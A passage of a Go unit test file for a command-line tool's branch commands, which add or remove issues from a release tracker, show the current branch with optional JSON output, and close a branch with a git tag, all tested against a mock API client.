				t.Errorf("Expected title '%s', got '%s'", tc.expectedTitle, mock.createIssueCalls[0].title)
			}
		})
	}
}

// =============================================================================
// REQ-019: Add Issue to Release
// =============================================================================

// AC-019-1: Given active release v1.2.0, When running `release add 42`,
// Then Release field on #42 set to "v1.2.0"
func TestRunBranchAddWithDeps_SetsReleaseField(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	// Active release exists
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	// The issue to add
	mock.issueByNumber = &api.Issue{
		ID:     "ISSUE_42",
		Number: 42,
		Title:  "Fix login bug",
	}
	// Project item for issue 42
	mock.projectItemID = "ITEM_42"

	cfg := testBranchConfig()
	// Add release field to config
	cfg.Fields["branch"] = config.Field{
		Field: "Release",
	}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchAddOptions{
		issueNumber: 42,
	}

	// ACT
	err := runBranchAddWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify SetProjectItemField was called with correct values
	if len(mock.setFieldCalls) != 1 {
		t.Fatalf("Expected 1 SetProjectItemField call, got %d", len(mock.setFieldCalls))
	}

	call := mock.setFieldCalls[0]
	if call.value != "v1.2.0" {
		t.Errorf("Expected field value 'v1.2.0', got '%s'", call.value)
	}
	if call.fieldID != "Release" {
		t.Errorf("Expected fieldID 'Release', got '%s'", call.fieldID)
	}
}

// AC-019-2: Given issue added, Then output: "Added #42 to release v1.2.0"
func TestRunBranchAddWithDeps_OutputsConfirmation(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	mock.issueByNumber = &api.Issue{
		ID:     "ISSUE_42",
		Number: 42,
		Title:  "Fix login bug",
	}
	mock.projectItemID = "ITEM_42"

	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{
		Field: "Release",
	}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, buf := newTestBranchCmd()
	opts := &branchAddOptions{
		issueNumber: 42,
	}

	// ACT
	err := runBranchAddWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := buf.String()
	expectedOutput := "Added #42 to release v1.2.0"
	if !strings.Contains(output, expectedOutput) {
		t.Errorf("Expected output to contain '%s', got '%s'", expectedOutput, output)
	}
}

// Test error when no active branch exists
func TestRunBranchAddWithDeps_NoActiveRelease_ReturnsError(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{} // No active release

	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{
		Field: "Release",
	}

	cmd, _ := newTestBranchCmd()
	opts := &branchAddOptions{
		issueNumber: 42,
	}

	// ACT
	err := runBranchAddWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err == nil {
		t.Fatalf("Expected error for no active release, got nil")
	}

	errMsg := err.Error()
	if !strings.Contains(errMsg, "no active branch found") {
		t.Errorf("Expected error to mention 'no active branch found', got: %s", errMsg)
	}
}

// =============================================================================
// REQ-039: Remove Issue from Release
// =============================================================================

// AC-039-1: Given issue #42 assigned to release, When running `release remove 42`,
// Then Release Text field cleared (set to empty)
func TestRunBranchRemoveWithDeps_ClearsReleaseField(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	mock.issueByNumber = &api.Issue{
		ID:     "ISSUE_42",
		Number: 42,
		Title:  "Fix login bug",
	}
	mock.projectItemID = "ITEM_42"
	mock.projectItemFieldValue = "v1.2.0" // Currently assigned

	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{
		Field: "Release",
	}

	cmd, _ := newTestBranchCmd()
	opts := &branchRemoveOptions{
		issueNumber: 42,
	}

	// ACT
	err := runBranchRemoveWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	if len(mock.setFieldCalls) != 1 {
		t.Fatalf("Expected 1 SetProjectItemField call, got %d", len(mock.setFieldCalls))
	}

	call := mock.setFieldCalls[0]
	if call.value != "" {
		t.Errorf("Expected field value to be empty (cleared), got '%s'", call.value)
	}
}

// AC-039-2: Given field cleared, Then output confirms "Removed #42 from release vX.Y.Z"
func TestRunBranchRemoveWithDeps_OutputsConfirmation(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	mock.issueByNumber = &api.Issue{
		ID:     "ISSUE_42",
		Number: 42,
		Title:  "Fix login bug",
	}
	mock.projectItemID = "ITEM_42"
	mock.projectItemFieldValue = "v1.2.0"

	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{
		Field: "Release",
	}

	cmd, buf := newTestBranchCmd()
	opts := &branchRemoveOptions{
		issueNumber: 42,
	}

	// ACT
	err := runBranchRemoveWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := buf.String()
	expectedOutput := "Removed #42 from release v1.2.0"
	if !strings.Contains(output, expectedOutput) {
		t.Errorf("Expected output to contain '%s', got '%s'", expectedOutput, output)
	}
}

// AC-039-3: Given issue not in any release, When running `release remove 42`,
// Then warning: "Issue #42 is not assigned to a release"
func TestRunBranchRemoveWithDeps_WarnsIfNotAssigned(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	mock.issueByNumber = &api.Issue{
		ID:     "ISSUE_42",
		Number: 42,
		Title:  "Fix login bug",
	}
	mock.projectItemID = "ITEM_42"
	mock.projectItemFieldValue = "" // Not assigned

	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{
		Field: "Release",
	}

	cmd, buf := newTestBranchCmd()
	opts := &branchRemoveOptions{
		issueNumber: 42,
	}

	// ACT
	err := runBranchRemoveWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error (warning only), got: %v", err)
	}

	output := buf.String()
	expectedWarning := "Issue #42 is not assigned to a release"
	if !strings.Contains(output, expectedWarning) {
		t.Errorf("Expected output to contain warning '%s', got '%s'", expectedWarning, output)
	}

	if len(mock.setFieldCalls) != 0 {
		t.Errorf("Expected 0 SetProjectItemField calls (nothing to clear), got %d", len(mock.setFieldCalls))
	}
}

// #1151: an issue assigned to another branch is not removed from the active one.
func TestRunBranchRemoveWithDeps_RefusesIssueOfAnotherBranch(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.issueByNumber = &api.Issue{ID: "ISSUE_42", Number: 42, Title: "Fix login bug", State: "OPEN"}
	mock.projectItemID = "ITEM_42"
	mock.projectItemFieldValue = "patch/v1.1.1"
	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	cmd, buf := newTestBranchCmd()

	err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 42}, cfg, mock)

	if err == nil {
		t.Fatalf("Expected a refusal, got output %q", buf.String())
	}
	expected := "issue #42 is assigned to branch patch/v1.1.1, not to the active branch v1.2.0"
	if err.Error() != expected {
		t.Errorf("Expected %q, got %q", expected, err.Error())
	}
	if len(mock.setFieldCalls) != 0 || len(mock.removeSubIssueCalls) != 0 || len(mock.removeLabelCalls) != 0 {
		t.Errorf("Expected nothing written, got setField=%d removeSubIssue=%d removeLabel=%d",
			len(mock.setFieldCalls), len(mock.removeSubIssueCalls), len(mock.removeLabelCalls))
	}
}

// A value that differs from the branch name in case only names the same branch.
func TestRunBranchRemoveWithDeps_AcceptsValueDifferingInCase(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: release/v1.2.0", State: "OPEN"},
	}
	mock.issueByNumber = &api.Issue{ID: "ISSUE_42", Number: 42, State: "OPEN"}
	mock.projectItemID = "ITEM_42"
	mock.projectItemFieldValue = "Release/v1.2.0"
	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	cmd, _ := newTestBranchCmd()

	if err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 42}, cfg, mock); err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	if len(mock.setFieldCalls) != 1 {
		t.Errorf("Expected the field to be cleared, got %+v", mock.setFieldCalls)
	}
}

// =============================================================================
// REQ-036: View Current Release
// =============================================================================

// AC-036-1: Given active release via active label, Then displays details (1 API call)
func TestRunBranchCurrentWithDeps_DisplaysActiveDetails(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssuesByLabels = []api.Issue{
		{
			ID:            "TRACKER_123",
			Number:        100,
			Title:         "Branch: v1.2.0 (Phoenix)",
			State:         "OPEN",
			SubIssueCount: 3,
		},
	}

	cfg := testBranchConfig()
	cmd, buf := newTestBranchCmd()
	opts := &branchCurrentOptions{}

	// ACT
	err := runBranchCurrentWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := buf.String()
	if !strings.Contains(output, "v1.2.0") {
		t.Errorf("Expected output to contain version 'v1.2.0', got '%s'", output)
	}
	if !strings.Contains(output, "#100") {
		t.Errorf("Expected output to contain tracker issue '#100', got '%s'", output)
	}
	if !strings.Contains(output, "Issues: 3") {
		t.Errorf("Expected output to contain 'Issues: 3', got '%s'", output)
	}

	// Verify only 1 API call was made (GetOpenIssuesByLabels, no GetProject/GetProjectItemsMinimal)
	if len(mock.getOpenIssuesByLabelsCalls) != 1 {
		t.Errorf("Expected 1 GetOpenIssuesByLabels call, got %d", len(mock.getOpenIssuesByLabelsCalls))
	}
	if len(mock.getProjectItemsMinimalCalls) != 0 {
		t.Errorf("Expected 0 GetProjectItemsMinimal calls, got %d", len(mock.getProjectItemsMinimalCalls))
	}
}

// AC-036-2: Given no active release, Then message: "No active release"
func TestRunBranchCurrentWithDeps_NoActiveRelease(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssuesByLabels = nil   // No active+branch match
	mock.openIssues = []api.Issue{} // No branch-only match either

	cfg := testBranchConfig()
	cmd, buf := newTestBranchCmd()
	opts := &branchCurrentOptions{}

	// ACT
	err := runBranchCurrentWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := buf.String()
	expectedMessage := "No active release"
	if !strings.Contains(output, expectedMessage) {
		t.Errorf("Expected output to contain '%s', got '%s'", expectedMessage, output)
	}
}

// AC: findActiveBranch prefers active+branch label query, falls back to title scan
func TestRunBranchCurrentWithDeps_ActiveLabelLookup(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssuesByLabels = []api.Issue{
		{
			ID:            "TRACKER_ACTIVE",
			Number:        200,
			Title:         "Branch: v2.0.0",
			State:         "OPEN",
			SubIssueCount: 5,
		},
	}

	cfg := testBranchConfig()
	cmd, buf := newTestBranchCmd()
	opts := &branchCurrentOptions{}

	// ACT
	err := runBranchCurrentWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := buf.String()
	if !strings.Contains(output, "v2.0.0") {
		t.Errorf("Expected output to contain 'v2.0.0', got '%s'", output)
	}

	// Should use active+branch labels
	if len(mock.getOpenIssuesByLabelsCalls) != 1 {
		t.Fatalf("Expected 1 GetOpenIssuesByLabels call, got %d", len(mock.getOpenIssuesByLabelsCalls))
	}
	call := mock.getOpenIssuesByLabelsCalls[0]
	if len(call.labels) != 2 || call.labels[0] != "active" || call.labels[1] != "branch" {
		t.Errorf("Expected labels [active, branch], got %v", call.labels)
	}
}

// AC: Falls back to title scan when no active label found
func TestRunBranchCurrentWithDeps_FallbackToTitleScan(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssuesByLabels = nil // No active+branch match
	mock.openIssues = []api.Issue{
		{
			ID:            "TRACKER_123",
			Number:        100,
			Title:         "Branch: v1.2.0",
			State:         "OPEN",
			SubIssueCount: 2,
		},
		{
			ID:     "OTHER_ISSUE",
			Number: 101,
			Title:  "Some other issue",
			State:  "OPEN",
		},
	}

	cfg := testBranchConfig()
	cmd, buf := newTestBranchCmd()
	opts := &branchCurrentOptions{}

	// ACT
	err := runBranchCurrentWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := buf.String()
	if !strings.Contains(output, "v1.2.0") {
		t.Errorf("Expected output to contain 'v1.2.0', got '%s'", output)
	}
	if !strings.Contains(output, "#100") {
		t.Errorf("Expected output to contain '#100', got '%s'", output)
	}
}

// #1151: only the active-label query fills SubIssueCount, so a tracker found by
// the title scan has its sub-issues counted.
func TestRunBranchCurrentWithDeps_CountsSubIssuesWithoutActiveLabel(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, State: "OPEN"},
		{ID: "ISSUE_2", Number: 42, State: "CLOSED"},
	}
	cmd, buf := newTestBranchCmd()

	if err := runBranchCurrentWithDeps(cmd, &branchCurrentOptions{}, testBranchConfig(), mock); err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	if !strings.Contains(buf.String(), "Issues: 2\n") {
		t.Errorf("Expected 'Issues: 2', got %q", buf.String())
	}
}

// A count that cannot be read is an error, not 'Issues: 0'.
func TestRunBranchCurrentWithDeps_SubIssueCountFailureIsReturned(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.getSubIssuesErr = errors.New("count refused")
	cmd, buf := newTestBranchCmd()

	err := runBranchCurrentWithDeps(cmd, &branchCurrentOptions{}, testBranchConfig(), mock)

	if err == nil || !strings.Contains(err.Error(), "count refused") {
		t.Fatalf("Expected the sub-issue error, got: %v", err)
	}
	if buf.Len() != 0 {
		t.Errorf("Expected no output, got %q", buf.String())
	}
}

// AC: --json outputs full JSON object
func TestRunBranchCurrentWithDeps_JSONFullOutput(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssuesByLabels = []api.Issue{
		{
			ID:            "TRACKER_123",
			Number:        100,
			Title:         "Branch: v1.2.0",
			State:         "OPEN",
			SubIssueCount: 2,
		},
	}
	mock.subIssues = []api.SubIssue{
		{Number: 41, Title: "Fix bug A", State: "CLOSED"},
		{Number: 42, Title: "Fix bug B", State: "OPEN"},
	}

	cfg := testBranchConfig()
	cmd, buf := newTestBranchCmd()
	opts := &branchCurrentOptions{jsonFlag: "*", jsonSet: true}

	// ACT
	err := runBranchCurrentWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := buf.String()
	// Should contain JSON with all fields
	if !strings.Contains(output, `"name":"v1.2.0"`) {
		t.Errorf("Expected JSON to contain name, got '%s'", output)
	}
	if !strings.Contains(output, `"tracker":100`) {
		t.Errorf("Expected JSON to contain tracker, got '%s'", output)
	}
	if !strings.Contains(output, `"number":41`) {
		t.Errorf("Expected JSON to contain issue 41, got '%s'", output)
	}
	if !strings.Contains(output, `"state":"done"`) {
		t.Errorf("Expected JSON to contain state 'done' for closed issue, got '%s'", output)
	}
	if !strings.Contains(output, `"state":"open"`) {
		t.Errorf("Expected JSON to contain state 'open' for open issue, got '%s'", output)
	}
}

// AC: --json=<fields> selects specific fields
func TestBranchCurrentOutputJSON_WriteFailureIsReturned(t *testing.T) {
	writeErr := errors.New("broken pipe")
	cmd := &cobra.Command{}
	cmd.SetOut(brokenPipeWriter{err: writeErr})
	tracker := &api.Issue{Number: 100, Title: "Branch: v1.2.0"}

	err := branchCurrentOutputJSON(cmd, &branchCurrentOptions{jsonFlag: "*", jsonSet: true},
		"testowner", "testrepo", tracker, "v1.2.0", 0, setupMockForBranch())

	if !errors.Is(err, writeErr) {
		t.Fatalf("expected the write failure to be returned, got: %v", err)
	}
}

func TestRunBranchCurrentWithDeps_JSONFieldSelection(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssuesByLabels = []api.Issue{
		{
			ID:            "TRACKER_123",
			Number:        730,
			Title:         "Branch: pmu/next-version",
			State:         "OPEN",
			SubIssueCount: 4,
		},
	}

	cfg := testBranchConfig()
	cmd, buf := newTestBranchCmd()
	opts := &branchCurrentOptions{jsonFlag: "tracker", jsonSet: true}

	// ACT
	err := runBranchCurrentWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := strings.TrimSpace(buf.String())
	if output != `{"tracker":730}` {
		t.Errorf("Expected JSON '{\"tracker\":730}', got '%s'", output)
	}
}

// AC: --json=tracker,issues returns both tracker and issues
func TestRunBranchCurrentWithDeps_JSONMultipleFields(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssuesByLabels = []api.Issue{
		{
			ID:            "TRACKER_123",
			Number:        730,
			Title:         "Branch: pmu/next-version",
			State:         "OPEN",
			SubIssueCount: 1,
		},
	}
	mock.subIssues = []api.SubIssue{
		{Number: 698, Title: "Praxis rebrand", State: "CLOSED"},
	}

	cfg := testBranchConfig()
	cmd, buf := newTestBranchCmd()
	opts := &branchCurrentOptions{jsonFlag: "tracker,issues", jsonSet: true}

	// ACT
	err := runBranchCurrentWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := strings.TrimSpace(buf.String())
	if !strings.Contains(output, `"tracker":730`) {
		t.Errorf("Expected JSON to contain tracker, got '%s'", output)
	}
	if !strings.Contains(output, `"number":698`) {
		t.Errorf("Expected JSON to contain issue 698, got '%s'", output)
	}
	if !strings.Contains(output, `"state":"done"`) {
		t.Errorf("Expected closed issue state to be 'done', got '%s'", output)
	}
	// Should NOT contain name field (not requested)
	if strings.Contains(output, `"name"`) {
		t.Errorf("Expected JSON to NOT contain 'name' field, got '%s'", output)
	}
}

// AC: issues array contains sub-issues with number, title, state (open/done)
func TestRunBranchCurrentWithDeps_JSONIssuesStateMapping(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssuesByLabels = []api.Issue{
		{
			ID:            "TRACKER_123",
			Number:        100,
			Title:         "Branch: v1.0.0",
			State:         "OPEN",
			SubIssueCount: 2,
		},
	}
	mock.subIssues = []api.SubIssue{
		{Number: 10, Title: "Open issue", State: "OPEN"},
		{Number: 11, Title: "Closed issue", State: "CLOSED"},
	}

	cfg := testBranchConfig()
	cmd, buf := newTestBranchCmd()
	opts := &branchCurrentOptions{jsonFlag: "issues", jsonSet: true}

	// ACT
	err := runBranchCurrentWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := strings.TrimSpace(buf.String())
	// OPEN maps to "open", CLOSED maps to "done"
	if !strings.Contains(output, `"state":"open"`) {
		t.Errorf("Expected 'open' state, got '%s'", output)
	}
	if !strings.Contains(output, `"state":"done"`) {
		t.Errorf("Expected 'done' state, got '%s'", output)
	}
}

// AC: --refresh removal doesn't break existing callers (no --refresh flag exists)
func TestRunBranchCurrentWithDeps_NoRefreshFlag(t *testing.T) {
	cmd := NewRootCommand()
	currentCmd, _, err := cmd.Find([]string{"branch", "current"})
	if err != nil {
		t.Fatalf("branch current command not found: %v", err)
	}

	flag := currentCmd.Flags().Lookup("refresh")
	if flag != nil {
		t.Fatal("Expected --refresh flag to NOT exist (removed)")
	}
}

// AC: No behavioral change for default text output (same format without --json)
func TestRunBranchCurrentWithDeps_DefaultTextOutput(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssuesByLabels = []api.Issue{
		{
			ID:            "TRACKER_123",
			Number:        100,
			Title:         "Branch: v1.2.0",
			State:         "OPEN",
			SubIssueCount: 3,
		},
	}

	cfg := testBranchConfig()
	cmd, buf := newTestBranchCmd()
	opts := &branchCurrentOptions{}

	// ACT
	err := runBranchCurrentWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	output := buf.String()
	// Verify exact format matches original
	if !strings.Contains(output, "Current Branch: v1.2.0") {
		t.Errorf("Expected 'Current Branch: v1.2.0', got '%s'", output)
	}
	if !strings.Contains(output, "Tracker: #100") {
		t.Errorf("Expected 'Tracker: #100', got '%s'", output)
	}
	if !strings.Contains(output, "Issues: 3") {
		t.Errorf("Expected 'Issues: 3', got '%s'", output)
	}
}

// AC: GetOpenIssuesByLabels error propagates
func TestRunBranchCurrentWithDeps_GetIssuesByLabelsError(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.getOpenIssuesByLabelsErr = errors.New("API error")

	cfg := testBranchConfig()
	cmd, _ := newTestBranchCmd()
	opts := &branchCurrentOptions{}

	// ACT
	err := runBranchCurrentWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err == nil {
		t.Fatal("Expected error, got nil")
	}
	if !strings.Contains(err.Error(), "failed to get branch issues") {
		t.Errorf("Expected error to contain 'failed to get branch issues', got: %v", err)
	}
}

// Test that release close closes the tracker issue
func TestRunBranchCloseWithDeps_ClosesTrackerIssue(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify CloseIssue was called
	if len(mock.closeIssueCalls) != 1 {
		t.Fatalf("Expected 1 CloseIssue call, got %d", len(mock.closeIssueCalls))
	}

	if mock.closeIssueCalls[0].issueID != "TRACKER_123" {
		t.Errorf("Expected to close TRACKER_123, got %s", mock.closeIssueCalls[0].issueID)
	}
}

// Test error when no active release
func TestRunBranchCloseWithDeps_NoActiveRelease_ReturnsError(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{} // No active release

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err == nil {
		t.Fatalf("Expected error for no active release, got nil")
	}

	errMsg := err.Error()
	if !strings.Contains(errMsg, "branch not found") {
		t.Errorf("Expected error to mention 'branch not found', got: %s", errMsg)
	}
}

func TestRunBranchCloseWithDeps_GetProjectError(t *testing.T) {
	// ARRANGE: GetProject only called when there are incomplete issues needing field ops
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	// Need an open sub-issue to trigger the deferred GetProject call
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Open issue", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	mock.getProjectErr = errors.New("failed to get project")

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err == nil {
		t.Fatal("Expected error, got nil")
	}
	if !strings.Contains(err.Error(), "failed to get project") {
		t.Errorf("Expected error to contain 'failed to get project', got: %v", err)
	}
}

func TestRunBranchCloseWithDeps_GetSubIssuesError_ReturnsError(t *testing.T) {
	// ARRANGE: GetSubIssues fails — branch close should fail
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.getSubIssuesErr = errors.New("failed to get sub-issues")

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err == nil {
		t.Fatal("Expected error, got nil")
	}
	if !strings.Contains(err.Error(), "failed to get") {
		t.Errorf("Expected error to contain 'failed to get', got: %v", err)
	}
}

// Test that branch close calls GetSubIssues with correct owner/repo/tracker
func TestRunBranchCloseWithDeps_UsesCorrectSubIssueParams(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify GetSubIssues was called with correct params
	if len(mock.getSubIssuesCalls) != 1 {
		t.Fatalf("Expected 1 GetSubIssues call, got %d", len(mock.getSubIssuesCalls))
	}

	call := mock.getSubIssuesCalls[0]
	if call.owner != "testowner" {
		t.Errorf("Expected owner %q, got %q", "testowner", call.owner)
	}
	if call.repo != "testrepo" {
		t.Errorf("Expected repo %q, got %q", "testrepo", call.repo)
	}
	if call.number != 100 {
		t.Errorf("Expected tracker number 100, got %d", call.number)
	}
}

// =============================================================================
// REQ-021: Release Git Tag
// =============================================================================

// taggedBranchMock has one active tracker for branch, with one open issue.
func taggedBranchMock(branch string) *mockBranchClient {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{{ID: "TRACKER_123", Number: 100, Title: "Branch: " + branch, State: "OPEN"}}
	mock.subIssues = []api.SubIssue{{ID: "ISSUE_5", Number: 5, Title: "Unfinished", State: "OPEN"}}
	mock.projectItemID = "ITEM_5"
	return mock
}

// AC-021-1: Given `release close --tag`, Then `git tag -a v1.2.0 -m "Release v1.2.0"` executed
// #1152: the tag is named after the part following the branch's prefix, so it
// never shares the branch's refname.
func TestRunBranchCloseWithDeps_WithTag_CreatesGitTag(t *testing.T) {
	cases := []struct{ branch, tag string }{
		{"release/v1.2.0", "v1.2.0"},
		{"patch/v1.9.1", "v1.9.1"},
		{"feature/ui/dark-mode", "ui/dark-mode"},
	}

	for _, tc := range cases {
		t.Run(tc.branch, func(t *testing.T) {
			mock := taggedBranchMock(tc.branch)
			cfg := testBranchConfig()
			cleanup := setupBranchTestDir(t, cfg)
			defer cleanup()
			cmd, out := newTestBranchCmd()

			err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: tc.branch, yes: true, tag: true}, cfg, mock)

			if err != nil {
				t.Fatalf("Expected no error, got: %v", err)
			}
			want := []gitTagCall{{tag: tc.tag, message: "Release " + tc.tag}}
			if !slices.Equal(mock.gitTagCalls, want) {
				t.Errorf("GitTag calls = %+v, want %+v", mock.gitTagCalls, want)
			}
			if line := "Tag created: " + tc.tag + "\n"; !strings.Contains(out.String(), line) {
				t.Errorf("expected %q in output, got:\n%s", line, out.String())
			}
		})
	}
}

// #1152: the dry run names the tag the close would create.
func TestRunBranchCloseWithDeps_DryRunNamesTagAfterPrefix(t *testing.T) {
	mock := taggedBranchMock("release/v1.2.0")
	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()
	cmd, out := newTestBranchCmd()

	err := runBranchCloseWithDeps(cmd, &branchCloseOptions{branchName: "release/v1.2.0", dryRun: true, tag: true}, cfg, mock)

	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	if want := "Would create git tag: v1.2.0\n"; !strings.Contains(out.String(), want) {
		t.Errorf("expected %q in output, got:\n%s", want, out.String())
	}
}

// #1152: a name with nothing after a prefix gives the tag no name of its own,
// so --tag is refused before anything is changed.
func TestRunBranchCloseWithDeps_TagWithoutPrefixIsRefused(t *testing.T) {
	cases := map[string]branchCloseOptions{
		"close":   {branchName: "v1.2.0", yes: true, tag: true},
		"dry run": {branchName: "v1.2.0", dryRun: true, tag: true},
	}

	for name, opts := range cases {
		t.Run(name, func(t *testing.T) {
			mock := taggedBranchMock("v1.2.0")
			cfg := testBranchConfig()
			cleanup := setupBranchTestDir(t, cfg)
			defer cleanup()
			cmd, _ := newTestBranchCmd()

			err := runBranchCloseWithDeps(cmd, &opts, cfg, mock)

